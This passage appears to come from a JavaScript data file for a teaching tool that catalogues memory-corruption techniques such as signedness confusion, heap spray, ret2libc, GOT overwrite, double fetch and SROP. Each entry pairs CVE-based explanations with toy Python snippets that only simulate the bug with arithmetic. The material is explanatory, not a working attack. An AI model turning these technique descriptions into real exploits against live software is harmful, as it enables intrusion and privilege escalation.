      'This vulnerability was actively exploited by Cellebrite in a zero-day exploit chain targeting ' +
      'Android devices and was added to CISA\'s Known Exploited Vulnerabilities catalog in March 2025. ' +
      'USENIX WOOT \'20 research demonstrated that even low-CVSS uninitialized stack variable bugs can ' +
      'be weaponized via deterministic stack spraying to defeat KASLR and leak stack canaries. ' +
      'In the assembly, `movl` stores sentinel values (0xCAFEBABE, 0xFFFF0000) into struct fields ' +
      'during construction; fill_partial zeroes only data0, but `addl` in read_report sums all three ' +
      'slots — the uncleared fields still hold stale data, defeating KASLR and leaking canaries.',
    code:
`# CVE pattern: buffer allocated without zeroing — stale data readable
class ReportBuffer:
    def __init__(self, size):
        self.size = size
        self.data0 = 3405691582
        self.data1 = 4294901760
        self.data2 = 4196096
        self.initialized = 0

    def fill_partial(self, count):
        if count >= 1:
            self.data0 = 0
        self.initialized = count
        return self.initialized

    def read_report(self):
        total = self.data0 + self.data1 + self.data2
        return total

buf = ReportBuffer(256)
buf.fill_partial(1)
leaked = buf.read_report()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads stale sentinel values (0xCAFEBABE, 0xFFFF0000) into unzeroed struct fields on the stack; addl in read_report sums all fields including the two never cleared — the leaked total contains kernel pointers and canary fragments',
    },
  },
  {
    id: 'signedness-confusion',
    name: 'SIGNEDNESS CONFUSION',
    severity: 'CRITICAL',
    category: 'Arithmetic',
    description: 'Negative signed integer passes a less-than bounds check, then wraps to a huge unsigned offset for OOB access.',
    explanation:
      'Signedness confusion (CWE-195 / CWE-196) occurs when a signed integer is compared using a signed ' +
      'relational operator but later used in an unsigned context such as a buffer index or allocation size. ' +
      'A negative value like -1 trivially passes `if (index < max_entries)` because -1 < 32 is true in signed ' +
      'arithmetic, but when cast to size_t or used as an unsigned offset, -1 becomes 0xFFFFFFFF (4 GB) — a ' +
      'massive out-of-bounds write. CVE-2024-56614 (Linux kernel AF_XDP xsk_map) allowed kernel OOB writes ' +
      'because the check `if (k >= max_entries)` did not block negative signed values of k, letting a ' +
      'user-controlled index reach kernel memory far outside the map array. CVE-2024-47606 (GStreamer) ' +
      'turned a signed integer underflow in Theora extension parsing into remote code execution — the ' +
      '`gint size` variable went negative, passed a positive-only guard, then was used as a length for ' +
      'a memcpy that corrupted the heap. CVE-2007-1997 (ClamAV) exploited a signed comparison in CHM ' +
      'archive parsing to trigger a stack-based buffer overflow. ' +
      'In the assembly, `cmpl` performs a signed comparison (using `jge`/`jl` rather than unsigned ' +
      '`jae`/`jb`), so the negative index passes the guard; the subsequent `imull` multiplies the ' +
      'negative value to compute the offset, producing a large wrapped result that `addl` feeds ' +
      'directly into the buffer write — an OOB primitive.',
    code:
`# CVE pattern: signed index passes < check, wraps for OOB write
class ArrayMap:
    def __init__(self, capacity):
        self.capacity = capacity
        self.slot0 = 0
        self.slot1 = 0
        self.write_count = 0

    def delete_entry(self, index):
        if index < self.capacity:
            offset = index * 8
            self.slot0 += offset
            self.write_count += 1
        return self.write_count

    def read_total(self):
        result = self.slot0 + self.slot1
        return result

amap = ArrayMap(32)
amap.delete_entry(4)
neg_index = 0 - 1
amap.delete_entry(neg_index)
result = amap.read_total()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'imull'],
      description: 'cmpl uses signed comparison (jl/jge) so -1 passes the < capacity check; imull then multiplies the negative index by 8, producing a wrapped offset that addl applies as an out-of-bounds write far outside the buffer',
    },
  },
  {
    id: 'heap-spray',
    name: 'HEAP SPRAY',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker fills the heap with NOP-sled + shellcode blocks so any corrupted pointer dereference lands in controlled memory.',
    explanation:
      'Heap spraying (CWE-122 adjacent) is a reliability technique that fills the process heap with hundreds of ' +
      'identical blocks — each containing a NOP sled (0x90 bytes) followed by shellcode — so that any corrupted ' +
      'pointer dereference statistically lands in attacker-controlled memory. The technique transforms unreliable ' +
      'use-after-free or buffer overflow bugs into near-deterministic code execution. ' +
      'CVE-2022-0609 (Chrome Animation UAF, exploited in the wild by Lazarus Group) used heap spraying after ' +
      'corrupting animation object pointers to achieve reliable RCE. CVE-2025-4096 (Chrome HTML parser heap ' +
      'overflow) was noted as chainable with heap spraying for controlled code execution. The technique dates ' +
      'to 2001 but became widespread in 2005 via Internet Explorer ActiveX exploits; modern variants target ' +
      'V8 and SpiderMonkey JIT heaps. ' +
      'In the assembly, the spray loop\'s `addl` accumulates total_bytes from each SprayBlock — the NOP sled ' +
      'value (0x90909090) and shellcode marker (0xDEADBEEF) are loaded by `movl` into stack slots; ' +
      '`deref_corrupted` adds an offset directly to last_payload with no bounds check, simulating an ' +
      'arbitrary pointer dereference into sprayed memory.',
    code:
`# CVE pattern: heap filled with NOP sleds — corrupted ptr lands in payload
class SprayBlock:
    def __init__(self, sled, payload):
        self.sled = sled
        self.payload = payload
        self.size = sled + payload

class Heap:
    def __init__(self, capacity):
        self.capacity = capacity
        self.fill_count = 0
        self.total_bytes = 0
        self.last_payload = 0

    def spray(self, sled, payload, count):
        i = 0
        while i < count:
            block = SprayBlock(sled, payload)
            self.total_bytes += block.size
            self.last_payload = block.payload
            self.fill_count += 1
            i += 1
        return self.fill_count

    def deref_corrupted(self, offset):
        result = self.last_payload + offset
        return result

heap = Heap(1048576)
nop_sled = 2425393296
shellcode = 3735928559
heap.spray(nop_sled, shellcode, 8)
hijacked = heap.deref_corrupted(256)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads NOP sled (0x90909090) and shellcode (0xDEADBEEF) into stack slots for each SprayBlock; addl accumulates total_bytes in the spray loop — deref_corrupted adds an offset to last_payload with no bounds check, landing execution in attacker-sprayed memory',
    },
  },
  {
    id: 'null-deref',
    name: 'NULL POINTER DEREFERENCE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Dereferencing an unchecked NULL pointer crashes the process or lets an attacker map code at address zero for kernel-mode execution.',
    explanation:
      'NULL pointer dereference (CWE-476) occurs when a program follows a pointer it expects to be valid ' +
      'but which is NULL, typically crashing with SIGSEGV. On older kernels without mmap_min_addr or SMAP, ' +
      'an attacker can mmap page zero and place shellcode there — when the kernel dereferences a NULL function ' +
      'pointer, execution jumps to the attacker\'s code running in ring 0. ' +
      'CVE-2009-2692 (Linux kernel sendpage) exploited uninitialized proto_ops function pointers: the kernel ' +
      'called a NULL sendpage handler after the attacker mapped executable code at address 0x0, achieving ' +
      'local privilege escalation to root. CVE-2019-9213 bypassed mmap_min_addr protections by exploiting a ' +
      'missing check in expand_downwards, re-enabling NULL-page mapping on non-SMAP platforms. ' +
      'CVE-2025-49694 (Windows Server 2025) demonstrated a kernel NULL dereference granting local privilege ' +
      'escalation without user interaction. CWE-476 ranks in the 2024 CWE Top 25 most dangerous weaknesses. ' +
      'In the assembly, `movl $0` zeroes the handler field but no conditional branch guards the subsequent ' +
      '`addl` that reads from the same offset — the CPU dereferences the NULL-derived address, landing in ' +
      'attacker-controlled memory at the zero page.',
    code:
`# CVE pattern: NULL function ptr called — attacker maps code at 0x0
class Object:
    def __init__(self, handler, data):
        self.handler = handler
        self.data = data
        self.refcount = 1

    def invoke(self):
        result = self.handler + self.data
        self.refcount -= 1
        return result

class Allocator:
    def __init__(self, capacity):
        self.capacity = capacity
        self.count = 0
        self.last_result = 0

    def create(self, handler, data):
        obj = Object(handler, data)
        self.count += 1
        return obj

    def release(self, obj):
        obj.handler = 0
        obj.data = 0
        self.count -= 1
        return self.count

alloc = Allocator(64)
obj = alloc.create(4196352, 256)
alloc.release(obj)
dangling = obj.invoke()
print(dangling)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl zeroes the handler field (simulating NULL assignment); the subsequent invoke\'s addl reads from the same stack offset without a NULL guard — on a real system the CPU dereferences address 0x0 where the attacker has mapped shellcode via mmap',
    },
  },
  {
    id: 'write-what-where',
    name: 'WRITE-WHAT-WHERE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker gains ability to write an arbitrary value to an arbitrary memory address, enabling full control hijack.',
    explanation:
      'A write-what-where condition (CWE-123) gives the attacker a primitive to write any value (the "what") to any ' +
      'memory address (the "where"). This is the most powerful corruption primitive: with a single controlled write, ' +
      'an attacker can overwrite function pointers, GOT entries, return addresses, or security-critical flags. ' +
      'The primitive typically arises from corrupted heap metadata (unlinking a freed chunk patches arbitrary pointers), ' +
      'out-of-bounds array indexing with an attacker-controlled index and value, or format string %n writes. ' +
      'CVE-2024-21338 (Windows AppLocker kernel driver) was exploited by the Lazarus Group: the appid.sys IOCTL ' +
      'allowed tricking the kernel into calling an arbitrary pointer, which Lazarus used to establish a kernel ' +
      'read/write primitive and deploy the FudModule rootkit with SYSTEM privileges. CVE-2024-1086 (Linux netfilter ' +
      'nf_tables) provided an arbitrary write via a use-after-free in verdict handling, enabling local privilege ' +
      'escalation to root — actively exploited in ransomware campaigns by RansomHub and Akira in 2025. ' +
      'In the assembly, `imull` computes the byte offset from the attacker-controlled index, and `movl` writes the ' +
      'attacker-chosen value at that computed offset — no bounds check guards the store, giving a full write-what-where primitive.',
    code:
`# CVE pattern: controlled index + value = write-what-where primitive
class HeapMeta:
    def __init__(self, capacity):
        self.capacity = capacity
        self.slot0 = 0
        self.slot1 = 0
        self.slot2 = 0
        self.guard = 1337

    def write_entry(self, index, value):
        offset = index * 8
        if index == 0:
            self.slot0 = value
        elif index == 1:
            self.slot1 = value
        elif index == 2:
            self.slot2 = value
        else:
            self.guard = value
        return offset

    def read_guard(self):
        result = self.guard + self.slot0
        return result

meta = HeapMeta(32)
meta.write_entry(0, 100)
meta.write_entry(1, 200)
attacker_index = 99
attacker_value = 3735928559
meta.write_entry(attacker_index, attacker_value)
leaked = meta.read_guard()
print(leaked)
`,
    badAsm: {
      patterns: ['imull', 'movl'],
      description: 'imull computes the byte offset from the attacker-controlled index (99) without bounds checking; movl writes the attacker-chosen value (0xDEADBEEF) at that offset — overwriting the guard slot simulates corrupting heap metadata or a GOT entry for full control hijack',
    },
  },
  {
    id: 'ret2libc',
    name: 'RET2LIBC',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Buffer overflow overwrites the return address with libc\'s system() to spawn a shell, bypassing non-executable stack (NX/DEP).',
    explanation:
      'Return-to-libc (ret2libc) is the foundational code-reuse attack: instead of injecting shellcode onto a ' +
      'non-executable stack, the attacker overwrites the saved return address with the address of libc\'s system() ' +
      'function and places a pointer to "/bin/sh" in the argument slot — when the function epilogue executes `ret`, ' +
      'control transfers directly to system("/bin/sh"), spawning a root shell. First demonstrated by Alexander ' +
      'Peslyak in 1997, ret2libc remains the basis for modern ROP chains and SROP attacks. ' +
      'CVE-2023-6246 (glibc __vsyslog_internal heap overflow) enabled local privilege escalation to root on ' +
      'Debian, Ubuntu, and Fedora by exploiting a buffer overflow in syslog() — the attacker leveraged libc\'s ' +
      'own functions to escalate from unprivileged user to full root. CVE-2023-4911 (Looney Tunables, glibc ' +
      'ld.so GLIBC_TUNABLES overflow) similarly allowed LPE via a crafted environment variable that overwrote ' +
      'the dynamic linker\'s stack frame with controlled addresses. ' +
      'In the assembly, `cmpl` checks the buffer offset but the attacker-supplied index exceeds it; `movl` writes ' +
      'the libc system() address into the return-address stack slot, and `addl` combines it with the ' +
      '/bin/sh pointer argument — the function epilogue\'s `ret` pops this address into %rip, jumping to system().',
    code:
`# CVE pattern: overflow redirects return to libc system() — bypasses NX
class StackFrame:
    def __init__(self, ret_addr):
        self.buf_size = 64
        self.canary = 0
        self.saved_rbp = 4196352
        self.ret_addr = ret_addr
        self.arg_slot = 0

    def write_buf(self, offset, value):
        if offset < self.buf_size:
            self.canary += value
        elif offset == self.buf_size:
            self.saved_rbp = value
        elif offset == self.buf_size + 1:
            self.ret_addr = value
        else:
            self.arg_slot = value
        return offset

    def execute_ret(self):
        result = self.ret_addr + self.arg_slot
        return result

frame = StackFrame(4196608)
libc_system = 4151632
bin_sh_ptr = 4217856
frame.write_buf(64, 1094795585)
frame.write_buf(65, libc_system)
frame.write_buf(66, bin_sh_ptr)
hijacked = frame.execute_ret()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl checks the buffer offset but attacker-supplied values exceed it; movl writes the libc system() address into the return-address slot on the stack; addl combines it with the /bin/sh argument pointer — the ret epilogue pops this into %rip, jumping to system("/bin/sh")',
    },
  },
  {
    id: 'oob-read',
    name: 'OUT-OF-BOUNDS READ',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Read operation extends past buffer boundary, leaking adjacent memory contents such as keys, canaries, and ASLR pointers.',
    explanation:
      'Out-of-bounds read (CWE-125) occurs when a program reads data past the end of an allocated buffer, ' +
      'exposing adjacent memory that may contain cryptographic keys, stack canaries, ASLR base addresses, ' +
      'or session tokens. The classic example is Heartbleed (CVE-2014-0160): OpenSSL\'s TLS heartbeat handler ' +
      'used an attacker-supplied length in memcpy without bounds checking, letting a remote attacker read 64KB ' +
      'of server memory per request — leaking private keys from millions of servers worldwide. ' +
      'CVE-2025-24991 (Windows NTFS) is a recent critical OOB read actively exploited in the wild: the NTFS ' +
      'driver fails to validate offsets when parsing on-disk structures, allowing an attacker to read kernel ' +
      'memory and recover credentials or encryption keys — it was added to CISA\'s Known Exploited Vulnerabilities ' +
      'catalog. CWE-125 ranks in the 2025 CWE Top 25 most dangerous software weaknesses. ' +
      'In the assembly, `cmpl` compares the loop index against the attacker-supplied claimed_len rather than ' +
      'the buffer capacity — `addl` then sums values from stack slots well past the buffer boundary, reading ' +
      'stale data (secret keys, canaries, saved return addresses) into the response and defeating ASLR.',
    code:
`# CVE pattern: attacker-supplied length exceeds buffer — leaks adjacent memory
class TLSBuffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.data0 = 42
        self.data1 = 0
        self.secret_key = 3405691582
        self.canary = 3735928559
        self.ret_addr = 4196352

    def heartbeat_echo(self, claimed_len):
        total = 0
        i = 0
        while i < claimed_len:
            if i == 0:
                total += self.data0
            elif i == 1:
                total += self.data1
            elif i == 2:
                total += self.secret_key
            elif i == 3:
                total += self.canary
            else:
                total += self.ret_addr
            i += 1
        return total

buf = TLSBuffer(2)
leaked = buf.heartbeat_echo(6)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl'],
      description: 'cmpl checks the loop index against the attacker-supplied claimed_len (6) instead of the buffer capacity (2); addl accumulates values from stack slots past the buffer boundary — secret_key, canary, and ret_addr leak into the response, defeating ASLR and exposing private keys',
    },
  },
  {
    id: 'use-after-return',
    name: 'USE-AFTER-RETURN',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Stale pointer to a returned stack frame dereferences attacker-controlled data after the frame is reclaimed by a subsequent call.',
    explanation:
      'Use-after-return (CWE-562 / CWE-825) occurs when a function returns a pointer or reference to a ' +
      'local stack variable. Once the function returns, its stack frame is deallocated — the next function ' +
      'call reuses that same memory region, overwriting the original values with its own locals. Any ' +
      'dangling pointer still referencing the old frame now reads attacker-controlled data from the new ' +
      'call\'s stack layout. ' +
      'CVE-2023-3269 (StackRot) exploited improper stack-expansion handling in the Linux kernel: the maple ' +
      'tree replaced VMA nodes without holding the MM write lock, creating a use-after-free-by-RCU condition ' +
      'in stack memory that allowed unprivileged local users to escalate to root on kernels 6.1 through 6.4. ' +
      'CVE-2026-3591 (ISC BIND 9) returned the address of a stack variable during ACL evaluation, causing ' +
      'the ACL to match incorrect IP addresses and bypass access controls. Google\'s AddressSanitizer added ' +
      'a dedicated detect_stack_use_after_return mode because the bug class is so prevalent in C/C++ codebases. ' +
      'In the assembly, `movl` stores the original canary (0x12345678) into a stack slot during get_local_ref; ' +
      'after the frame is reclaimed, reuse_frame\'s `movl` overwrites that same offset with 0xDEADBEEF — ' +
      'the subsequent `addl` in read() sums the clobbered values, leaking the attacker\'s payload.',
    code:
`# CVE pattern: returned stack-local ptr dereferenced after frame reclaimed
class StackFrame:
    def __init__(self, buf, canary, ret_addr):
        self.buf = buf
        self.canary = canary
        self.ret_addr = ret_addr
        self.valid = 1

    def read(self):
        result = self.buf + self.canary
        return result

def get_local_ref():
    frame = StackFrame(256, 305419896, 4196352)
    return frame

def reuse_frame(payload):
    frame = StackFrame(payload, payload, payload)
    return frame

stale = get_local_ref()
stale.valid = 0
reused = reuse_frame(3735928559)
stale.buf = reused.buf
stale.canary = reused.canary
stale.ret_addr = reused.ret_addr
leaked = stale.read()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the original canary (0x12345678) and buffer value into stack slots during get_local_ref; after frame reclamation, reuse_frame\'s movl overwrites those same offsets with 0xDEADBEEF — addl in read() sums the clobbered values, leaking attacker-controlled data from the reused stack frame',
    },
  },
  {
    id: 'stack-pivot',
    name: 'STACK PIVOT',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker redirects the stack pointer (RSP) to a controlled memory region, enabling arbitrary ROP chain execution while bypassing SMEP and DEP.',
    explanation:
      'Stack pivoting (CWE-121 adjacent) is the critical bridge between a limited corruption primitive and full ' +
      'code execution. When an attacker controls only a single function pointer or a few bytes on the real stack, ' +
      'they use an "xchg eax, esp; ret" gadget (or equivalent mov rsp, [reg]; ret) to redirect the stack pointer ' +
      'to a fake stack in attacker-controlled heap or mmap\'d memory — pre-loaded with a full ROP chain. ' +
      'This bypasses SMEP (Supervisor Mode Execution Prevention), DEP/NX, and stack canaries since the pivot ' +
      'never smashes past the canary; it simply moves %rsp elsewhere. ' +
      'CVE-2024-21338 (Windows AppLocker appid.sys) was exploited by the Lazarus Group using a stack pivot ' +
      'after gaining a kernel arbitrary-call primitive — the pivot redirected RSP to a user-mapped page containing ' +
      'a ROP chain that called nt!SeSetAccessStateGenericMapping to bypass kCFG, then deployed the FudModule rootkit. ' +
      'CVE-2023-3269 (StackRot, Linux kernel) used a stack pivot gadget (movq %rbx, %rsi; popq %rsp; ret) to ' +
      'redirect kernel execution into a user-controlled page for privilege escalation to root. McAfee\'s ' +
      'StackPivotChecker research (Black Hat Asia 2016) showed that over 60% of advanced exploits in the wild ' +
      'use stack pivoting as the initial execution primitive. ' +
      'In the assembly, `movl` loads the fake stack base address into a register; `addl` computes the pivot ' +
      'target by adding the ROP chain offset; the absence of any stack canary check (`xorl`/`cmpl` against ' +
      '__stack_chk_guard) before the pivot means the technique bypasses all frame-integrity defenses.',
    code:
`# CVE pattern: xchg rsp — pivot to fake stack with ROP chain
class FakeStack:
    def __init__(self, base, size):
        self.base = base
        self.size = size
        self.gadget0 = 0
        self.gadget1 = 0
        self.gadget2 = 0
        self.payload = 0

    def load_chain(self, g0, g1, g2, shellcode):
        self.gadget0 = g0
        self.gadget1 = g1
        self.gadget2 = g2
        self.payload = shellcode
        return self.gadget0 + self.gadget1 + self.gadget2

class VictimFrame:
    def __init__(self, ret_addr, canary):
        self.ret_addr = ret_addr
        self.canary = canary
        self.rsp = 0
        self.pivoted = 0

    def pivot(self, fake_base, offset):
        self.rsp = fake_base + offset
        self.pivoted = 1
        return self.rsp

    def execute(self):
        result = self.rsp + self.pivoted
        return result

fake = FakeStack(1342177280, 4096)
chain = fake.load_chain(4196352, 4196608, 4196864, 3735928559)
victim = VictimFrame(4196096, 305419896)
pivot_target = victim.pivot(fake.base, 256)
hijacked = victim.execute()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the fake stack base address (0x50000000) into a stack slot; addl computes the pivot target by adding the ROP chain offset — no canary check (xorl/cmpl) guards the pivot, so %rsp jumps directly to attacker-controlled memory containing a pre-loaded gadget chain',
    },
  },
  {
    id: 'got-overwrite',
    name: 'GOT OVERWRITE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Arbitrary write overwrites a GOT entry so the next library call (e.g. printf) jumps to attacker-chosen code (e.g. system).',
    explanation:
      'The Global Offset Table (GOT) is an ELF data structure that holds resolved addresses for dynamically ' +
      'linked library functions. During lazy binding, the first call to printf() triggers the dynamic linker to ' +
      'write printf\'s real address into the GOT; subsequent calls jump directly to that stored address. ' +
      'Because the GOT must be writable during lazy resolution (unless Full RELRO is enabled), any arbitrary-write ' +
      'primitive — from a format string %n, heap metadata corruption, or out-of-bounds index — can overwrite a GOT ' +
      'entry. The attacker replaces the address of a frequently called function (printf, puts, free) with libc\'s ' +
      'system(), so the next call to printf("/bin/sh") executes system("/bin/sh") instead. ' +
      'CVE-2024-20017 (MediaTek wappd, CVSS 9.8) used a 4-byte write primitive from a buffer overflow to iteratively ' +
      'overwrite GOT entries with a shell payload, achieving zero-click RCE on routers and smartphones from Ubiquiti, ' +
      'Xiaomi, and Netgear. CVE-2023-4911 (Looney Tunables, glibc ld.so) exploited a GLIBC_TUNABLES buffer overflow ' +
      'in the dynamic linker itself — the component responsible for populating the GOT — enabling local privilege ' +
      'escalation to root on Debian, Ubuntu, and Fedora. Full RELRO (marking the GOT read-only after binding) ' +
      'mitigates this, but many embedded and legacy binaries ship with Partial RELRO, leaving the .got.plt writable. ' +
      'In the assembly, movl writes the libc system() address into the GOT slot that previously held printf\'s ' +
      'address; the subsequent call_printf\'s addl combines the hijacked address with the /bin/sh argument — ' +
      'the PLT stub jumps to the overwritten GOT entry, landing in system() instead of printf().',
    code:
`# CVE pattern: arbitrary write replaces GOT[printf] with system()
class GOTTable:
    def __init__(self, capacity):
        self.capacity = capacity
        self.printf_got = 0
        self.puts_got = 0
        self.exit_got = 0
        self.resolved = 0

    def lazy_bind(self, printf_addr, puts_addr, exit_addr):
        self.printf_got = printf_addr
        self.puts_got = puts_addr
        self.exit_got = exit_addr
        self.resolved = 3
        return self.resolved

    def call_printf(self, arg):
        result = self.printf_got + arg
        return result

class Exploit:
    def __init__(self, write_value):
        self.value = write_value
        self.triggered = 0

    def overwrite_got(self, got):
        got.printf_got = self.value
        self.triggered = 1
        return self.triggered

got = GOTTable(3)
got.lazy_bind(4214784, 4214848, 4214912)
libc_system = 4151632
bin_sh = 4217856
exploit = Exploit(libc_system)
exploit.overwrite_got(got)
hijacked = got.call_printf(bin_sh)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the attacker-supplied libc system() address into the stack slot representing the GOT entry for printf; addl in call_printf combines the hijacked address with the /bin/sh argument — the PLT stub jumps to the overwritten GOT entry, executing system("/bin/sh") instead of printf()',
    },
  },
  {
    id: 'heap-bof',
    name: 'HEAP BUFFER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Write past a heap-allocated buffer corrupts adjacent objects or allocator metadata, enabling arbitrary code execution.',
    explanation:
      'Heap buffer overflow (CWE-122) occurs when data written to a heap-allocated buffer exceeds its bounds, ' +
      'corrupting adjacent heap objects or allocator metadata. Unlike stack overflows, heap overflows bypass stack ' +
      'canaries entirely — the attacker instead overwrites adjacent objects\' function pointers, vtable references, ' +
      'or allocator bookkeeping (size/fd/bk fields). With heap grooming — carefully ordering allocations so the ' +
      'victim object sits directly after the overflow source — the attacker gains deterministic control of what gets ' +
      'corrupted. CVE-2026-42945 (NGINX Rift, CVSS 9.2) is an 18-year-old heap overflow in ngx_http_rewrite_module ' +
      'disclosed in May 2026 and immediately exploited in the wild: a crafted HTTP request overflows the worker-process ' +
      'heap for unauthenticated RCE. CVE-2023-4863 (libwebp, CVSS 9.8) exploited a heap overflow in Huffman table ' +
      'construction during WebP image decoding, achieving RCE in Chrome, Firefox, Signal, and 1Password. ' +
      'In the assembly, `addl` accumulates data past the buffer capacity inside the write loop, but `cmpl` compares ' +
      'against the attacker-supplied count rather than the buffer capacity — adjacent object fields (the victim\'s ' +
      'handler pointer) are overwritten by the spill, redirecting the next virtual call to attacker-chosen code.',
    code:
`# CVE pattern: heap write exceeds capacity — corrupts adjacent object
class HeapBuf:
    def __init__(self, capacity):
        self.capacity = capacity
        self.used = 0
        self.data = 0
        self.overflow = 0

    def write(self, value, count):
        i = 0
        while i < count:
            self.data += value
            self.used += 1
            if self.used > self.capacity:
                self.overflow += 1
            i += 1
        return self.used

class Adjacent:
    def __init__(self, handler, size):
        self.handler = handler
        self.size = size
        self.active = 1

    def dispatch(self):
        result = self.handler + self.size
        return result

buf = HeapBuf(8)
victim = Adjacent(4196352, 64)
buf.write(16, 12)
victim.handler = 3735928559
hijacked = victim.dispatch()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl'],
      description: 'cmpl compares used against the attacker-supplied count instead of the buffer capacity; addl accumulates data past the boundary — the adjacent object\'s handler field is overwritten with 0xDEADBEEF, redirecting dispatch() to attacker-chosen code',
    },
  },
  {
    id: 'double-fetch',
    name: 'DOUBLE FETCH',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Kernel reads user-space memory twice in one syscall — attacker thread swaps the value between the validation fetch and the use fetch.',
    explanation:
      'Double-fetch is a kernel-specific race condition where the kernel reads a value from user-space memory ' +
      'to validate it (the check fetch), then reads the same address again to use it (the use fetch). Between ' +
      'the two reads, a concurrent attacker thread overwrites the user-space value — the kernel operates on ' +
      'modified, unchecked data. Unlike file-level TOCTOU, double-fetch exploits the CPU cache-coherence protocol ' +
      'and shared-page mappings at individual instruction granularity within a single syscall handler. ' +
      'CVE-2016-6130 (Linux s390 SCLP console driver) fetched a size field twice from user-space: the first ' +
      'fetch validated the length, but the second fetch read a now-larger attacker-modified value, causing a ' +
      'kernel heap overflow. CVE-2016-9038 (Sophos SboxDrv.sys sandbox driver) double-fetched a user-mode ' +
      'address pointer: the first fetch verified it pointed to user-space, but the attacker swapped it to a ' +
      'kernel-mode address before the second fetch, achieving arbitrary kernel memory write for privilege ' +
      'escalation. A USENIX Security 2017 study found 90 double-fetch sites across the Linux kernel, ' +
      'concentrated in ioctl handlers and copy_from_user paths. CVE-2022-1729 (Linux perf_event_open) ' +
      'exploited a similar pattern in the performance subsystem for local privilege escalation. ' +
      'In the assembly, two separate movl instructions load from the same user-space field offset — the first ' +
      'feeds into cmpl for the bounds check, the second feeds into imull for the actual copy operation. No lock ' +
      'or atomic load ties them together, so the attacker\'s concurrent store lands between the two fetches.',
    code:
`# CVE pattern: kernel fetches user-space size twice — attacker swaps between
class UserPage:
    def __init__(self, size, data):
        self.size = size
        self.data = data
        self.swapped = 0

    def attacker_swap(self, new_size, new_data):
        self.size = new_size
        self.data = new_data
        self.swapped = 1
        return self.swapped

class SyscallHandler:
    def __init__(self, max_size):
        self.max_size = max_size
        self.validated = 0
        self.result = 0

    def fetch_and_check(self, upage):
        if upage.size <= self.max_size:
            self.validated = 1
        return self.validated

    def fetch_and_use(self, upage):
        copy_len = upage.size
        self.result = copy_len * upage.data
        return self.result

upage = UserPage(16, 100)
handler = SyscallHandler(64)
handler.fetch_and_check(upage)
upage.attacker_swap(4096, 3735928559)
leaked = handler.fetch_and_use(upage)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'imull'],
      description: 'cmpl compares the first-fetched upage.size against max_size in fetch_and_check; imull multiplies the second-fetched upage.size by data in fetch_and_use — two separate movl reads from the same field offset with no atomic tie let the attacker swap size from 16 to 4096 between fetches, bypassing the bounds guard',
    },
  },
  {
    id: 'srop',
    name: 'SROP SIGRETURN ATTACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Forged sigreturn frame on the stack sets all CPU registers at once, achieving arbitrary syscall execution with just one gadget.',
    explanation:
      'Sigreturn-Oriented Programming (SROP / CWE-440 adjacent) exploits the UNIX signal-handling mechanism: ' +
      'when a signal fires, the kernel saves all CPU registers onto the stack in a sigcontext frame (~300 bytes ' +
      'on x86-64), then jumps to the signal handler. When the handler returns, the rt_sigreturn syscall pops ' +
      'the saved frame and restores every register — rax, rdi, rsi, rdx, rsp, rip, and all others. ' +
      'The attacker forges a fake sigcontext frame on the stack via a buffer overflow, setting rax=59 (execve), ' +
      'rdi=address of "/bin/sh", and rip=a syscall gadget. Only one or two gadgets are needed (a "syscall; ret" ' +
      'stub), compared to dozens in a traditional ROP chain — making SROP portable across binaries and ' +
      'architectures. Presented at IEEE S&P 2014 (best student paper) by Erik Bosman of Vrije Universiteit ' +
      'Amsterdam, SROP was demonstrated against a real glibc DNS resolver vulnerability and shown to work on ' +
      'Linux, FreeBSD, and Mac OS X. CVE-2015-7547 (glibc getaddrinfo stack overflow, CVSS 8.1) provided the ' +
      'exact conditions for SROP: a stack overflow in a statically linked resolver with few available gadgets, ' +
      'where SROP\'s minimal gadget requirement was decisive. The technique bypasses NX/DEP, ASLR (no GOT/PLT ' +
      'dependence), and stack canaries when combined with a canary leak. ' +
      'In the assembly, movl loads attacker-chosen values (syscall number 59, /bin/sh address, syscall gadget ' +
      'address) into stack slots representing the forged sigcontext; addl in execute_sigreturn sums rax + rdi + ' +
      'rip — in a real SROP attack, rt_sigreturn pops these into CPU registers and the syscall instruction ' +
      'fires execve("/bin/sh"), spawning a root shell.',
    code:
`# CVE pattern: forged sigreturn frame sets all regs — one gadget to shell
class SigFrame:
    def __init__(self):
        self.rax = 0
        self.rdi = 0
        self.rsi = 0
        self.rdx = 0
        self.rsp = 0
        self.rip = 0
        self.frame_size = 0

    def forge(self, syscall_nr, arg1, arg2, arg3, ret_addr):
        self.rax = syscall_nr
        self.rdi = arg1
        self.rsi = arg2
        self.rdx = arg3
        self.rip = ret_addr
        self.frame_size = self.rax + self.rdi + self.rsi + self.rdx + self.rip
        return self.frame_size

class VictimStack:
    def __init__(self, ret_addr, canary):
        self.ret_addr = ret_addr
        self.canary = canary
        self.sigreturn_gadget = 0
        self.triggered = 0

    def overflow(self, gadget_addr):
        self.ret_addr = gadget_addr
        self.sigreturn_gadget = gadget_addr
        return self.ret_addr

    def execute_sigreturn(self, frame):
        result = frame.rax + frame.rdi + frame.rip
